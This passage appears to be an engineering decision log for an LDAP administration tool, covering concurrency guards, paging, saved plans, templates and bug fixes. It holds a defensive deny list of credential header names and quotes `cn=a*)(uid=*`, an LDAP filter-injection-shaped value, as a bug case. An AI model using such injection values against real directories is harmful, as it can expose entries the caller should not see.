  put in front does not matter. A line over 1 MiB is counted as
  unrecognised and the rest is read; at most 200,000 searches wait for
  their result line at once.
- **An and is excused by an indexed branch only when the server did not
  mark the search.** 389 DS's `notes=U` on `(&(objectClass=person)(title=x))`
  says the index it had was not enough, so every unindexed branch is then a
  suspect; for a search counted only for its duration, an indexed branch
  serves the and -- unless it is on `objectClass`, which narrows almost
  nothing. Nothing under a not is suggested, and an ordering match needs the
  equality index on both servers.
- **A backend is one holding an index**, in both the CLI (a snapshot file,
  which carries no RootDSE) and the API, so the two attribute searches
  alike. Both servers index `objectClass` on every database they create.
- **The schema is not checked.** The proposal said an attribute the schema
  lacks would not be suggested; that needs a schema read the CLI's snapshot
  does not carry, and a staged index on such an attribute is refused when
  it is planned anyway.
- **The web upload is JSON** (`{"log": …}`), like every request body Alder
  takes, so the same-origin rule needs no exception; the page refuses a file
  over 15 MiB and names the command line.
- **`config.RefusalInWords`** moved out of `internal/api`, so the CLI and the
  API word a blocked index the same way.

### 2026-10-31 — a rebase finds encoded and OID-typed DNs inside values

The 2026-10-16 entry left three spellings of a DN unrecognised inside a
value: percent-encoded URLs, escaped commas and types written as OIDs. Each
is a way a development `memberURL`, `aci` or saved-search filter keeps naming
production's entries with nothing said. What was settled:

- **Read twice, never rewritten.** The value is read as written and, when it
  holds a `%` or a backslash, once more with percent encodings and DN hex
  escapes (`\XX`) decoded in one pass. A backslash before anything but two
  hex digits keeps the byte after it, so `\\2C` is a backslash and text, not
  a comma. Either reading finding the suffix is enough. An escaped comma
  read as a separator can name a value that is not below the suffix
  (`cn=a\2Cdc=alder,dc=test`); `\,` already read that way. Over-reporting
  is the safe side for something that only reports.
- **Types by RFC 4519, not by schema.** The long names and numeric OIDs of
  `dc`, `o`, `ou`, `c`, `l`, `st`, `cn`, `uid` and `street`, with or without
  RFC 1779's `OID.` prefix, are folded to the short name in the value and in
  the suffix. They are fixed by the RFC, so `internal/project` stays offline
  and takes no new input. A suffix named with another type is found only as
  written.
- **Nothing else changes**: the reason stays `contains_dn`, the cost stays
  linear (at most two passes), and the plan and exit status are untouched.

### 2026-10-31 — saved plans will carry renames and moves

`docs/proposals/saved-renames.md` was accepted with every open question as
recommended. A saved rename expects the entry's identity (`entryUUID` or
`nsUniqueId`) and its RDN values, not its whole content; branch moves are in
the first slice, with a `subordinates` count the plan shows and the saved
plan expects; `parent_missing` becomes a plan conflict for every rename whose
new superior does not exist; no flag is needed to save a move that leaves
references dangling; and the saved-plan format stays version 1. What the
build settles is recorded when it lands.

### 2026-10-31 — saved renames, as built

`docs/proposals/saved-renames.md`, as accepted. What the build settled:

- **The identity is whichever the entry returns.** `alder plan --out` reads
  the entry with its operational attributes and expects `entryUUID` if it
  has one, else `nsUniqueId`, with every value the RDN's attribute types
  hold. It is compared by the attribute's equality rule like any expected
  value; the fingerprint folds it in, so a replaced entry is stale at apply.
- **The count is of everything below, not of children.** One subtree search
  with no attributes, as `GET /count` makes, now shared (`countSubtree`). The
  plan counts up to 10,000 and says "at least" past it; a saved plan refuses
  to save a move it could not count whole. The expectation counts to one more
  than it expects, so checking it costs no more than the reviewed subtree.
- **A leaf expects 0.** The plan reports `subordinates` only for an entry
  with children, and a saved rename of a leaf expects none below it, so a
  child added between review and apply is seen.
- **`parent_missing` reads only the new superior**, and only for a move:
  a rename in place keeps a parent that exists. A parent added, or moved
  there, earlier in the same set counts as there.
- **Saving checks the count again.** `sameAsShown` compares each item's
  `subordinates` between the plan shown and the plan of the saved changes,
  like membership and references.
- **The CLI and the web reader refuse a rename** without an identity value
  and a `subordinates` count, or with an exhaustive expectation.

### 2026-10-31 — more header names refused for request logging

From the security review of 1.39 to 1.42. `--log-request-header` refused
`Authorization`, `Proxy-Authorization`, `Cookie`, `Set-Cookie` by exact name
and `token`, `secret`, `password`, `key` anywhere in a name. A deployment's
own credential headers passed: `X-Authorization` (a bearer value under
another name), `X-Session-Id`, Cloudflare Access's `Cf-Access-Jwt-Assertion`
and an AWS load balancer's `X-Amzn-Oidc-Data`, both signed identity
assertions an application behind the proxy accepts as a login.

- **The word list grows**: `authorization`, `cookie`, `session`,
  `credential`, `jwt`, `assertion`, `oidc`, `saml`, `passwd`. COMPATIBILITY
  1.40 already says a later release may refuse more names, never fewer.
- **Some refusals are of headers that are not secrets**, such as
  `X-Amzn-Oidc-Identity`. A false refusal costs an operator one different
  flag value; a false acceptance writes a credential into every log line.
- **The 128-byte cut stays the second line of defence**, not the first: it
  keeps a JWT's signature out of the log, but an opaque bearer value is
  usually shorter than 128 bytes.

### 2026-11-01 — saved plans carry password changes, without the password

Accepted in [proposals/saved-password-changes.md](proposals/saved-password-changes.md),
with its three open questions answered as recommended.

- **The plan holds the intent, the apply holds the secret.** A signed plan
  is a file that lives forever, and hard rule 6 says a password is never
  written to one. What a reviewer can judge is "this entry gets a new
  password", so that is what is saved and signed.
- **The entry is bound by its identity only**, as a rename is, without its
  RDN or what is below it: a password change is about the account, and an
  edit to any other attribute does not change what was reviewed.
- **Order and count, not lines keyed by DN.** A DN can hold any character,
  and a file format with escaping is one more thing to get wrong; the plan
  lists the DNs in order, and the terminal asks in that order too.
- **A count that does not match is exit 7, a usage error**, before anything
  is read from the directory. The proposal said 2, which `alder diff` and
  `--detailed-exitcode` already use for something else.
- **Never from the environment.** The bind password reads `ALDER_*`; a new
  user password has no reason to be inherited by every child process.
- **`POST /plan` binds a password supplied at apply to no secret**, under a
  marker no apply can match, so a baseline from such a plan is never
  accepted: the apply plans again with the password. `ChangeRecord.Validate`
  refuses such a record, so nothing applies it by mistake.
- **No generation in Alder.** Length, alphabet and delivery are the
  caller's policy (Alder Server generates at apply).

### 2026-11-25 — entry templates come back, with the next free uid and gid

The 2026-11-16 product review found creating a user the widest gap against
LDAP Account Manager and phpLDAPadmin: the creation wizard is correct, but it
asks the person to know that a login needs `inetOrgPerson` and
`posixAccount`, which attributes those require, and which `uidNumber` is
free. It asked whether the 2026-10-22 shelving should be reopened; the owner
answered yes. This reverses that entry and narrows the 2026-09-05 one:
creation is still generated from the schema in the wizard, and a template is
a second way in for the shapes a site creates every week.

- **A template composes an add change and nothing more**, as the wizard does.
  It goes to the same plan, the same LDIF and the same Apply or Stage. There
  is no template-specific write path.
- **Templates are configuration, not state.** Built-ins ship with Alder; an
  operator adds `*.template.yaml` files with `alder serve --templates DIR`,
  read at start. A broken file stops the server with the file named. Nothing
  is stored, so the charter's "stateless" holds.
- **A field is a variable, not an attribute.** Typed values reach the entry
  only through `attributes` that name them as `{field}`, so a reviewer of the
  file sees every derivation. Blank optional values are dropped.
- **Each template is checked against the connected schema** before it is
  offered: classes defined, one structural class, every required attribute
  always set, nothing set that is not permitted. A built-in that does not fit
  is hidden, which is how one server gets `posixGroup` alone (OpenLDAP,
  STRUCTURAL) and the other `groupOfNames` plus `posixGroup` (389 DS,
  AUXILIARY): capability checks, not vendor checks.
- **The next free number is one more than the highest in the range**, read by
  paged `(attr=*)` searches over every naming context when the template is
  rendered. Not an ordering filter: OpenLDAP's `nis.schema` gives
  `uidNumber` no ordering rule. Not the first gap: a reused number inherits a
  departed account's files. Refused (409) rather than guessed when the range
  is full, the server cut the search short, a referral hides part of the
  tree, or more than 500,000 entries hold it.
- **It is a suggestion, not a reservation.** Two renders at the same moment
  get the same number. Reserving would mean a counter entry Alder writes
  outside any reviewed change, which is the one thing a template must not do.
  The documented answer is the directory's own uniqueness check (OpenLDAP
  `unique`, 389 DS attribute uniqueness).
- **Ranges default to 10000-60000**, the usual `UID_MAX`/`GID_MAX`, so a
  directory account never collides with a local one. A site that numbers
  differently replaces the built-in with a file of the same name.
- **Not in this slice:** initial group memberships (a second change, which
  belongs in the changeset), templates inside an Alder project, a CLI
  command, and client-certificate login (still an open question).


### 2026-12-25 — a refused write carries the server's own words

The 2026-09-04 entry withheld every server diagnostic and stood by it. A
review then showed what that costs on a write: `ldapadd` says "attribute
'mail' not allowed", Alder said "Object Class Violation (code 65)" and a
generic hint. This narrows it rather than reversing it.

- **Kept for a refused write only, and only for codes about the change's
  content**: 16 to 21, 53, 64 to 67 and 69. There the diagnostic describes
  the bound user's own request, to that user, and it is what they need to fix
  it. It goes out as `serverMessage` on the error, beside `hint`, never
  inside it.
- **Still withheld for binds, reads, access refusals (50) and missing entries
  (32)**, which is where a diagnostic can name an entry the caller may not
  know exists or tell apart two refusals the code keeps together.
- **Printable, trimmed and bounded** to about 300 characters, and not part of
  the driver error's `Error()`, so it reaches neither a log line nor any
  message that was not written to carry it.

### 2026-12-25 — interrupts at the apply question, and an empty apply without --yes

The 2026-12-24 CLI review found Ctrl+C at `apply`'s `[y/N]` question ignored:
the read sat in the foreground while the signal cancelled the command's
context, so a `y` typed afterwards sent an apply that was already cancelled,
and the person was told some changes "may have been written" when none were.
It also found an idempotent CI job failing for want of `--yes` when there was
nothing to apply.

- **The question reads on a goroutine and gives way to the context**, as the
  password prompt already did. Ctrl+C or SIGTERM at the question exits 5
  (`interrupted`, "nothing was written"), the code that already means "not
  confirmed, nothing written"; no new exit code under the 1.x promise. The
  context is checked again just before the apply is sent.
- **An apply already sent is waited for.** The server does not learn that a
  client left, so abandoning the request only turns a known outcome into an
  unknown one. The first interrupt says the command is waiting for the answer;
  a second stops waiting and reports `outcome_unknown`. `--timeout` still
  bounds it.
- **SIGTERM is handled as Ctrl+C is**, so a CI cancel or a container stop
  closes the session instead of leaking it until it times out.
- **Without a terminal and without `--yes`, the command plans before it
  refuses.** This narrows the 2026-09-05 "refuses before connecting" rule and
  the matching line of the project entry: a plan is a read, and "nothing is
  sent unconfirmable" still holds for the apply itself. A plan with nothing to
  apply exits 0; one with something to apply exits 5 as before.

### 2026-12-25 — a signature covers its signer label and time

The 2026-12-24 CLI review edited the `signer` and `signedAt` of a signed plan
and `alder verify` still printed the edited name and time beside "trusted":
version 1 signed `alder-signed/1\n` and the compact payload, nothing else,
while SIGNING.md said `signedAt` was inside the signed record. A report that
reads "signed by alice, today" must not be editable by whoever holds the file.

- **A versioned signature, not a changed one.** New signatures carry
  `"version": 2` and sign `alder-signed/2\n`, then the signature's version,
  algorithm, key id, signer and signedAt, each JSON-quoted on its own line,
  then the compact payload. A JSON string holds no raw line break, so no label
  can move a field boundary. Removing or changing `version` changes the
  context line, so a version 2 signature cannot be passed off as version 1.
- **Version 1 still verifies.** Documents signed by 1.15-1.43 sit in
  repositories and CI caches; refusing them would break every pipeline that
  adopted signing. `verify` marks a trusted version 1 signature "label and
  time not signed", the result carries `metadataSigned`, and
  `--require-signed-labels` refuses it for a site that has re-signed. Trust
  and `--min-signers` still count keys, never labels, so neither depends on
  the version.
- **The envelope becomes version 2 when it holds a version 2 signature.** An
  older release then refuses it as a version it does not read, rather than
  verifying it and showing a label it believes is covered. A version 2
  signature inside an envelope that says version 1 is refused as invalid.
  Co-signing a version 1 document keeps the first signature as it is.
- **The web view is not changed here**: the server's signature object does not
  yet carry `metadataSigned`, so the web interface shows a version 1 label as
  it did. The command line, where signed plans are applied, says it.

### 2026-12-25 — `alder get` and `alder search`, as built

The 2026-12-24 CLI review found no ad-hoc read in the client: the only one was
`project search NAME --env`, which needs a project. `alder get DN` and
`alder search FILTER --base DN` are that read without a project.

- **No new endpoint and no client-side LDAP.** They send exactly what a saved
  search sends: `GET /export/ldif` for LDIF, `POST /search` for `--json`. The
  code is the saved search's, given a base, scope, filter, attributes and
  limit from the command line instead of a file. The 2026-09 condition for
  the client -- it implements none of what the endpoints do -- holds.
- **They need a running `alder serve`**, like every directory command. A
  serverless mode is a separate question, not answered here.
- **Output is chosen with `--json`, not `-o ldif|json`.** `-o` names a file
  on every other command, and `--json` is how every other command asks for
  JSON; reads go to standard output.
- **`get` of a missing entry exits 3**, so a script can tell "not there" from
  a failure (8). A `search` that matches nothing is an answer, exit 0, as for
  a saved search.

### 2026-12-25 — The tree reaches every child, a page at a time

The 2026-12-24 review found the tree stopped at the first 500 children of a
node ("more children than were listed") with no way to the rest (GAP-3).

- **A "Show more children…" row, not a bigger page.** The tree reads 500
  children per request and the next 500 only when asked, so opening a
  container of 100,000 costs one page. The row is a tree item: the arrow keys
  reach it, Enter or Space reads the next page, and focus moves to the first
  child it brought. It also says to press Ctrl K (⌘K) to find an entry by
  name, which is usually what somebody that far down wants.
- **The continuation carries an offset beside the server's cookie.** A
  paged-results cookie belongs to the connection, and OpenLDAP keeps one
  paged search per connection: any search in between (the search page, the
  jump box, another big container) and the tree's cookie is refused (502 in
  the conformance case without this). So `/tree`'s `cookie` is now opaque
  base64url of a version byte, the number of children already listed and the
  server's cookie. When the server refuses the cookie, the listing starts
  over and steps past that many children a page at a time, keeping none, and
  continues. 389 DS keeps several paged searches per connection and never
  takes that path, but nothing here asks which server it is.
- **Pages are sorted within themselves, not across.** Re-sorting everything
  on each page would move children already on screen. A container that
  changes between pages can show a child twice or not at all until it is
  reopened, as any paging over a live directory does.
- **`hiddenChildren` counts every page listed so far**, not only the last;
  before, a last page on a server publishing `numSubordinates` would have
  called the earlier pages hidden.
- A server without the paged results control still lists one page and says
  the rest are reachable by search: there is no cookie to continue with.

### 2026-12-25 — the baseline holds when the write lands

The 2026-12-24 feature review raced two sessions applying plans made from the
same state: both were applied in fourteen trials of fifteen, the second
silently replacing the first. The baseline check read the entry and compared;
the write followed as a separate operation, and a write landing between them
was invisible to both. The 2026-09-12 entry's "every baseline is checked
before the first change runs" was true and was not the guarantee FEATURES.md
states.

- **The condition goes to the directory, not a lock in Alder.** A per-entry
  lock inside one process would have fixed the review's exact repro, two
  sessions on one Alder, and nothing else: a second Alder, a script or another
  tool writes past it. Only the directory sees every writer, so the write
  carries its condition there and the server evaluates it in the same
  operation. The conformance case races two separate Alder instances, each
  with its own plan key, for that reason.
- **Where the server advertises the Assertion control (RFC 4528), the write
  asserts the entry's `entryCSN`.** It is read in the same read the baseline
  is checked against -- read separately it could describe a change made after
  the check, and asserting it would let exactly that change be overwritten.
  The control is always critical: a non-critical assertion is one a server
  may skip. Asserting the baseline's own attribute values was the review's
  suggestion and was not taken: a filter cannot say "these values and no
  others", an attribute without an equality rule makes the filter undefined
  and every write fail, and a secret cannot be put in one. The cost of the CSN
  is that a change to an unrelated attribute in the milliseconds between the
  check and the write also refuses it; planning again shows the same change
  and applies.
- **Without the control, a modify is made self-checking, and only where its
  effect cannot change.** A replacement of an attribute whose values the
  check saw is preceded in the same modify by a deletion of exactly those
  values, so a concurrent change to any of them fails the modify with
  `noSuchAttribute`. Considered and rejected: turning the replacement into
  delete-old plus *add*-new, which leaves a value somebody added meanwhile in
  place and so writes something other than the reviewed change; turning a
  replacement of an empty single-valued attribute into an add, which a value
  the bind cannot read would refuse forever. The rule is that a guard may
  only ever turn a write into no write, and a unit test pins it by applying
  both forms to the checked entry and to moved ones.
- **The LDIF shown stays the change, and the guard is not in it.** The
  charter asks for the exact change to be shown before any write, and the
  change -- what the directory ends up holding -- is exactly the reviewed one
  whenever the write succeeds. The assertion is a precondition whose value is
  read at apply time, after the review; the self-checking deletion names the
  values the baseline already binds. Putting either in the LDIF would make
  the reviewed, exported, re-runnable artifact carry one apply's
  precondition, and planning the guarded form instead was ruled out because
  the interface sends the staged copy of an exact change, which the plan's
  record would then no longer match. PLAN.md says what goes on the wire.
- **A refused write is stale only when the baseline says so.** An assertion
  failure is stale by definition. `noSuchAttribute`, `attributeOrValueExists`,
  `noSuchObject` and `entryAlreadyExists` are also what a change that was
  never going to work produces, so for those the baseline is checked again
  and only one that no longer verifies turns the refusal into `plan_stale`.
  Otherwise "plan again" would get the operator the same refusal.
- **Stale at the write answers like stale at the check.** `409 conflict`,
  `cause: plan_stale`, nothing applied. In a set after earlier changes have
  run, the outcome carries the same code and cause with a message that does
  not claim nothing was applied, because something was.
- **What remains is written down, not implied away.** On a server without the
  control: a value added to a multi-valued attribute whose other values were
  left alone, or set on an empty one, between check and replacement; and the
  attributes the self-checking form does not touch (naming attributes,
  options, secrets, rules outside the set, more than 256 values). Schema and
  configuration entries are never guarded. A second change to an entry the
  same set already wrote goes unguarded, since the set's own write would
  refuse it. The 389 DS 3.1.2 checked here does not advertise the control and
  returns no `entryCSN`; CI's pinned c9s image could not be pulled to check,
  and the code reads the capability and the attribute rather than assuming
  either way -- a server with the control and no `entryCSN` gets the
  self-checking form.

### 2026-12-25 — locking an account, and a password generator

The 2026-12-24 feature review listed both as still absent (baseline gaps #3
and #4). The charter excludes end-user self-service and password reset; an
administrator disabling an account is neither.

- **The lock is the server's change, beside the unlock.** `PolicyReport.lock`
  carries it and `lockUnavailable` says why there is none. The attribute is
  chosen by what the schema defines — `nsAccountLock` → `TRUE`,
  `pwdAccountLockedTime` → `000001010000Z` — not by a vendor name.
- **On the ppolicy overlay it is offered only where it would bite.** Measured
  on the harness: with `000001010000Z` in place a bind still succeeds where no
  policy applies, and where the policy has `pwdLockout: FALSE`. A lock that
  does not lock, under a badge that says "account locked", is worse than none.
  The harness OpenLDAP has no `olcPPolicyDefault` (configuring one crashes the
  pinned slapd; see slapd.conf), so its accounts are lockable only once they
  name a policy. Reported, not changed.
- **Replace, not add.** An entry may already hold `nsAccountLock: false`; an
  add would then be a second value or a refusal.
- **Read when chosen.** The "Lock account" row in More costs no request until
  it is picked; the bulk "Stage locks" reads each selected account's report,
  four at a time, and says which were left out and why.
- **The generator is crypto.getRandomValues with rejection sampling**, 20
  characters by default, at least one lower, upper, digit and symbol (a server
  checking quality refuses a password that happens to have none), symbols that
  survive a shell and an LDIF line unquoted. It is raised to the policy's
  `pwdMinLength` / `passwordMinLength` where the report carries one. The
  value lives in the dialog's state only: shown once with a copy button, never
  logged, stored, or put in a URL, and gone when the dialog closes. Not in
  the CLI: its only password prompt supplies, at apply, a password already
  chosen for a saved plan, where a generated one could not be the right one.

### 2026-12-25 — a subtree delete re-checks its containers; a delete binds the whole entry

The 2026-12-25 feature review (NEW-1, NEW-5) found a planned subtree delete
stopping half way when a child appeared between plan and apply, and, on a
server without the Assertion control, a delete overtaking an edit landed after
its plan.

- **Containers are re-checked before the first change, not at their turn.** A
  one-level `1.1` search per planned delete, bounded at the children the set
  removes plus one, run after every baseline verifies. A child the set does not
  remove refuses the whole set as `plan_stale`, nothing written. Checking at
  the container's own turn would find it after the leaves were gone, which is
  the failure being fixed. Not folded into the baseline: a child appearing is a
  different failure with a different explanation, and the plan already reports
  it as `has_children`.
- **A delete's baseline binds every user attribute** (`*` in the token's
  dependency list). What a delete destroys is the whole entry, so an edit the
  reviewer did not see is a reason to stop. On OpenLDAP the `entryCSN`
  assertion already refused it; on 389 DS 3.1.2 this is what does, for any edit
  before the check. The moment between the check and the delete stays open
  there and is written down in PLAN.md. Rejected: a no-op self-checking modify
  just before the delete -- it is a second check, not a condition on the
  delete, so it leaves the same window and adds a write to the entry. Tokens
  already issued carry their dependency list, so they verify as before.

### 2026-12-25 — a paging cookie is bound to its connection; /search continues like the tree

The 2026-12-25 feature review (NEW-3, NEW-4): sent through another session,
a 389 DS paging cookie started the listing over and ended it after one page
with `truncated: false`; on OpenLDAP a `/search` continuation after any other
paged search on the session was an opaque 502 "Protocol Error".

- **The driver stamps every cookie it hands out with the connection that
  issued it** (a process-wide generation, renewed on reconnect) and refuses one
  stamped with another before the server sees it, as
  `directory.ErrPagingCookieOutlived`. OpenLDAP's protocol error on a
  continuation is reported as the same error. Rejected: trusting the server's
  answer, because 389's restart is indistinguishable from a short last page.
- **`/search` takes the tree's continuation** (offset + cookie), and both go
  through one helper, `pageFrom`: a refused or outlived cookie starts the
  listing over and steps past what was already returned, a bounded page at a
  time. The continuation also carries a 32-bit mark of the listing's first
  entry, so a server that answers a cookie by starting over is caught even on
  the connection that issued it. Version 2 of the token; version 1 tree tokens
  still decode. A `/search` cookie from before this is refused as not one Alder
  issued (400): it carried no offset to continue from, and cookies live for
  one listing.
- **openapi.yaml's promise is now true** for the tree and stated for `/search`.
  Where the error still reaches a caller (nothing to fall back on), it is
  `409 conflict` with "start again from the first page", not a 502.

### 2026-12-25 — a reference that is a required attribute's last value blocks the cleanup

The 2026-12-25 feature review (NEW-2): deleting a person who is a
`groupOfNames`' only member, with the offered reference cleanup, staged a
`delete member` the directory refuses; "Apply N of M" then applied the delete
without it, leaving the dangling reference the cleanup was offered to prevent.

- **`/references` says so** (`lastRequiredValue`), from the referring entry's
  own object classes and every value of the attribute, so it holds on a server
  where `member` is optional (389 DS) and not on one where it is required.
- **The cleanup flags it and stages nothing.** It names the entry that would be
  left empty and says to add another value or delete it first. Rejected:
  proposing to delete the group (a destructive change the person did not ask
  for, found by a side panel), and a placeholder member (Alder has no such
  convention, and inventing one would put a value in the directory nobody
  chose). Staging the rest would reproduce the bug.
- **A rename is unaffected**: it replaces the value in one modify, which never
  leaves the attribute empty.
- Not changed here: "Apply N of M" itself, for sets staged by hand. The set the
  cleanup builds can no longer contain the invalid item.

### 2026-12-25 — preflight: an unrecorded source is unknown, not a different product

N4 of the 2026-12-25 UI review: every change package preflighted against the
server it was made on said "Source and target are different products". A
package records its source product only when asked (`recordSource`,
`--record-source`), as CHANGE-PACKAGES.md says, and preflight counted the
missing name as a difference. `crossVendor` is now true only when both sides
name a product and the names differ. The default stays off: provenance is
opt-in by design, and turning it on is a format-policy decision, not a fix.

### 2026-12-25 — three more plan checks; two structural classes left to the directory

The 2026-12-25 feature review listed the plan's remaining blind spots (BUG-9).
Each rule below was measured on the harness before it was written: the change
is refused by both servers, so planning it `invalid` withholds nothing either
would accept.

- **Integer syntax** (`invalid_integer_value`, a new problem code): RFC 4517's
  rule exactly — `0`, or an optional minus and digits without a leading zero.
  Both servers refuse `abc`, `007`, `-0`, `+5`, `" 5"`, `1e3` with 21 and accept
  `-5` and twenty-three digits, so there is no size bound.
- **A modify of `objectClass` is judged against the whole entry**, read with
  `*` in the plan's one read for that change only (never part of the
  baseline): an attribute no remaining class permits is
  `attribute_not_permitted`; an attribute a newly added class requires and the
  entry lacks is `missing_required_attribute`. Only newly required attributes
  are judged, so an attribute the old classes required and this bind cannot
  read is not called missing.
- **A rename with `deleteOldRdn`** that removes the last value of a required
  naming attribute the new RDN does not carry (`cn=mv+sn=rdn` to `cn=renamed`)
  is `missing_required_attribute`.
- **Not added: two structural object classes.** OpenLDAP refuses
  `groupOfNames` + `posixGroup` (65) and `person` + `organizationalUnit`; the
  harness 389 DS accepts both. Calling it invalid would withhold a change one
  target server accepts, which validate.go's rule forbids, and the plan has no
  per-item warning to carry it as one.

### 2026-12-25 — memberUid resolved through uid in /members, the audit and plan impact

GAP-4 of the 2026-12-25 feature review: `/references` found posixGroups by
login, but `/members` called every `memberUid` unresolvable, the audit called
every one `not_a_dn`, and a delete's plan impact did not count them.

- **One rule, both directions.** A login names the entries in the group's
  naming context whose `uid` holds it exactly (`memberUid` is
  `caseExactIA5Match` on both servers; a search on `uid` is not, so the hits
  are filtered byte for byte). `memberuid.go` holds the resolver.
- **/members**: a login exactly one entry holds is a member, `through:
  memberUid`; none or two stays in `unresolvable`.
- **The audit**: a login nobody holds is in `notFound` like a DN; up to 200
  logins are searched for one by one, past that each naming context's `uid`
  values are read once, under the audit's existing bound.
- **Plan impact**: a delete, or a rename that changes a `uid` naming value and
  drops the old one, counts the posixGroups naming the login; a move does not.
  One `(memberUid=*)` probe per naming context first, so a directory without
  posixGroups pays one search and no per-entry reads.

### 2026-12-28 — a paging continuation is bound to its request and spent once

NEW-F3 of the 2026-12-25 final review: on 389 DS a continuation sent a second
time (a retry after a lost response) returned the page after the one it had
returned, and one sent with another filter or base was applied to that search
instead. OpenLDAP repeats the page and refuses the mismatch, so only one
target was wrong, silently.

- **Bound to the request.** A continuation (format version 3) carries an
  eight-byte digest of the listing it continues -- the tree's parent, or
  /search's base, scope, parsed filter and attributes (in any order or case)
  -- and of the position it continues from. Sent with anything else it is
  `409 conflict`, and the server never sees its cookie. A digest, not a MAC:
  a forged one buys nothing a request of its own could not ask for. It names
  no session, so a continuation carried to another session still continues
  (NEW-3).
- **Spent once, refused after.** Each continuation carries a random nonce,
  and the first page answered from it spends it; a second use is `409
  conflict`, "start the listing again". Refused rather than re-read from the
  offset because a client that sends the same cookie twice has lost track of
  where it is, and an answer that looks like the next page would hide that.
  A page that fails gives its claim back, so retrying a failed request works.
  The interface's listings always follow the newest cookie, so they never
  meet the refusal.
- **What it costs.** The process remembers the last 65,536 spent nonces
  (about a megabyte); a replay of an older one is answered as the first use
  was. Versions 1 and 2 of the token are refused as not Alder's: a token lives
  as long as one listing.

### 2026-12-28 — a subtree delete looks at its containers again while it runs

The 2026-12-25 final review measured the window NEW-1 left: a child added
while a planned subtree delete was deleting the leaves passed the check made
before the run, and in 2 of 10 tight races on the harness OpenLDAP the set
deleted all 20 leaves and stopped at the container with a bare
`notAllowedOnNonLeaf`.

- **Looked at again, where it is cheap.** Before each delete or move of a
  child of a container the set deletes later -- every child up to 32, then
  every thirty-second of them -- and right before the container's own
  delete, one one-level search for no attributes, bounded at the children the
  set removes there plus three. A container of ten thousand children costs
  about 32 searches. Leaves are not looked below again: that would double
  every subtree delete's searches for the rarest case, which the directory's
  refusal reports anyway.
- **A stop says what appeared.** Nothing run yet: `409`, `plan_stale`, as
  the check before the run answers. Otherwise a `failed` outcome, `conflict`
  with `plan_stale`, naming up to three new children and their container,
  and saying the changes before it were applied. A container delete refused
  with `notAllowedOnNonLeaf` gets the same outcome, with what is below it
  read after the refusal.
- **No assertion on the parent.** The brief suggested asserting on the
  container's state where the Assertion control exists. An assertion
  conditions the operation on its own target, so it cannot make a leaf's
  delete depend on its parent, and adding a child does not move the parent's
  `entryCSN` on OpenLDAP, so asserting on the container at its own delete
  sees nothing the delete's `notAllowedOnNonLeaf` does not. Recorded so it is
  not tried again.
- Measured after: 20 leaves, a child added 0-18 ms into the apply, two runs
  of ten trials on the harness OpenLDAP: 7 to 9 refused before any write, the
  others stopped after one or two leaves, every one naming the child. The
  harness 389 DS was not running when this was written, so it is unmeasured
  there. `docs/PLAN.md` lists what remains.

The 409's detail now says "1 entry ... has" or "N entries ... have" rather
than "entry(ies)".

### 2026-12-28 — without the Assertion control: a precheck before a delete, a guarded add of values

The 2026-12-25 final review left two writes unguarded on a server without the
Assertion control (389 DS 3.1.2 in the harness): a delete still won over an
edit landed in the moment after its check (7 of 10 racing trials), and an
add of a value to an attribute that held some was sent as it was. Both are
narrowed; neither is closed, and `docs/PLAN.md` lists what remains.

- **A delete is preceded by a no-op modify.** Right before it, one modify
  deletes every value of every attribute it can name and adds each straight
  back: the attributes a self-checking deletion may name (a known equality
  rule, no options, no secret, not objectClass), minus the naming attributes
  (some servers refuse to delete a naming value even to put it back) and the
  DN-valued ones (see below), fewest values first, at most 256 values. It
  changes nothing but the modification time of an entry deleted the next
  moment. Refused with `noSuchAttribute` or `noSuchObject`, it is the stale
  write the delete would have been: the delete is not sent, and the refusal
  is reported as `plan_stale` the usual way, after the baseline is checked
  again. Refused for anything else -- a bind that may delete and not modify,
  typically -- it proves nothing and the delete is sent as before, so no
  delete that worked stops working. The reviewed LDIF is unchanged: the
  precheck is a precondition, like the assertion.
- **An add of values to an attribute holding up to 16 is self-checking.**
  The held values are deleted and added back with the new ones, in the same
  modify: it fails if any of them was removed or changed, and otherwise leaves
  exactly what the add alone would. Past 16 values the request grows for
  little: an add never overwrites a concurrent edit, it only lands beside it.
- **DN-valued attributes are left out of both.** On 389 DS a delete and
  re-add of `member` values makes the memberOf plugin rewrite every member
  entry -- writes on entries nobody reviewed. The existing replacement guard
  still names them, as it did: a replacement of members changes those
  entries anyway.
- Exercised on both servers by asking for the forms a server without the
  control gets (`TestTheGuardsWithoutTheAssertionControl`): an edit between
  check and write refuses each with 16 and leaves the edit standing; nothing
  in the way, each has exactly the reviewed effect.

### 2026-12-28 — the first review's open bugs 10, 12, 13, 15 and 16

The 2026-12-25 final review left BUG-10, 15 and 16 open and BUG-12 and 13
partly fixed (2026-12-24 review numbering). Each fix below needed no product
decision; what was left is said with why.

- **BUG-10, a schema add colliding with a defined OID or name.** A new
  problem code, `definition_exists` (a conflict): an added definition whose
  OID the schema defines for anything, or one of whose names it defines for
  the same kind under another OID, unless the same change deletes it (a
  replacement) or the set removed it earlier. Written to the subschema
  subentry itself, an add with the same OID and names is how
  `BuildSchemaChange` replaces a definition in place, and goes through; the
  review's repro, the same add to `cn={4}alder,cn=schema,cn=config`, is a
  conflict. Judged on the schema's structure, not on the vendor.
- **BUG-12, a certificate without `;binary`.** The 17 a server answers for
  `userCertificate` and the other RFC 4523 attributes sent without the
  option now says to send `name;binary`, not "check the spelling". Left: the
  plan stays silent and the editor does not add the option. One target
  (OpenLDAP) requires it and the other accepts both, and nothing a server
  announces says which, so a plan rule would either withhold a change 389 DS
  accepts or branch on the vendor.
- **BUG-13, template values.** A value of a DN-syntax attribute that does
  not parse as a DN is refused at render (400), as both servers refuse it. A
  posix account whose `gidNumber` no posixGroup this session can read holds
  renders with `warnings` in the response: the directory accepts it, and a
  group created afterwards is legitimate. Left: the interface does not show
  `warnings` yet (the web screens are another change's), and nothing checks
  that the uid is free elsewhere, which stays the directory's job.
- **BUG-15, the filter suggestion.** "e.g. (…)" is offered only when the
  wrapped input parses; `cn=a*)(uid=*` is told to combine filters with
  `(&...)` or `(|...)` instead.
- **BUG-16, the index caveat.** It said neither server indexes existing
  entries on its own. OpenLDAP builds an index added through `cn=config`
  from the existing entries itself, in the background; 389 DS needs a
  reindex task. The caveat, `alder indexes advise --help`, CLI.md and
  CONFIG-SNAPSHOTS.md now say so.

### 2026-12-28 — "Save plan" in the changeset review

The 2026-12-25 final review: a saved plan could be loaded in the web
interface (2026-10-16) but only the command line could make one. The
changeset review now has **Save plan** beside a checked plan, and it writes
the file `alder plan --output` writes, which `alder apply --plan` and *Load
plan* read.

